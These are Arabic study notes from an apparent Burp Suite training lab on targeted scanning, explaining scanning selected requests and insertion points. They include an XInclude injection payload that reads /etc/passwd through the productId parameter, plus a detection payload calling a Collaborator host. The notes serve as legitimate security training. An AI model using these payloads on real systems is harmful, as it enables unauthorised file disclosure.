
## الهدف

استخدام **Burp Scanner** أثناء الـ Manual Testing لتسريع اكتشاف الثغرات، وليس الاعتماد عليه بالكامل.

---

# الفكرة الأساسية

```
Manual Testing
       +
Burp Scanner
       =
Faster & Better Results
```

Burp يساعد في:

- اكتشاف Attack Vectors بسرعة.
- تقليل الوقت في الاختبارات المتكررة.
- تركيز الجهد على الاستغلال اليدوي.

---

# 1. Scan Specific Request

بدل عمل Full Scan للموقع كله:

```
Interesting Request
        ↓
Right Click
        ↓
Active Scan
```

مثال:

```
POST /product/stock
```

Burp يختبر هذا الـ Request فقط.

---

# 2. Scan Selected Insertion Point

إذا كنت تشك في Parameter معين فقط:

```
Highlight Parameter
        ↓
Scan Selected Insertion Point
```

الميزة:

- أسرع.
- يقلل الـ Noise.
- يركز على Input واحد.

---

# 3. Non-Standard Data Structures

إذا كانت القيمة تحتوي أكثر من جزء:

```
user=048857-carlos
```

بدلاً من اختبار القيمة كلها:

```
048857-[carlos]
```

حدد الجزء المطلوب فقط ثم Scan.

---

# Scanner Workflow

```
Find Interesting Request
            │
            ▼
Targeted Scan
            │
            ▼
Attack Vector
            │
            ▼
Manual Exploitation
```

---

# مهم

Burp Scanner:

- يكتشف وجود Attack Vector.
- لا يحل اللاب.
- لا يختار دائماً أفضل مكان للاستغلال.

المختبر هو من:

- يحدد الـ Payload.
- يحدد الـ Insertion Point الصحيح.
- يستغل الثغرة.

---

# Lab Summary

## Lab

```
Discovering vulnerabilities quickly with targeted scanning
```

## الهدف

قراءة:

```
/etc/passwd
```

---

# الفكرة

تم استخدام Burp Scanner على:

```
POST /product/stock
```

واكتشف:

```
External Service Interaction
```

باستخدام:

```
XInclude Injection
```

---

# Payload الذي استخدمه Burp

```xml
<zvc xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include href="http://BURP-COLLABORATOR"/>
</zvc>
```

الهدف منه:

التأكد أن السيرفر ينفذ:

```
HTTP Requests
```

أي اكتشاف:

```
SSRF / XXE Attack Vector
```

---

# الاستغلال الحقيقي

بدلاً من:

```
http://collaborator
```

استخدم:

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

---

# أهم درس

المشكلة لم تكن في الـ Payload.

المشكلة كانت في:

```
Wrong Insertion Point
```

أنا جربت:

```
storeId
```

والصحيح كان:

```
productId
```

---

# Lesson Learned

Burp قد يكتشف الثغرة...

لكن يجب عليك تحديد:

- أين تحقن؟
- ماذا تحقن؟
- كيف تستغل الثغرة؟

---

# Takeaways

- لا تعتمد على Full Scan.
- استخدم Targeted Scan.
- راجع دائماً الـ Attack Vector.
- لا تفترض أن أول Parameter هو الصحيح.
- جرّب أكثر من Insertion Point.
- Scanner يرشدك... والخبرة تكمل الاستغلال.

---

# Keywords

- Targeted Scanning
- Active Scan
- Manual Insertion Point
- Attack Vector
- XInclude
- XXE
- SSRF
- File Read
- Burp Collaborator
- Manual Verification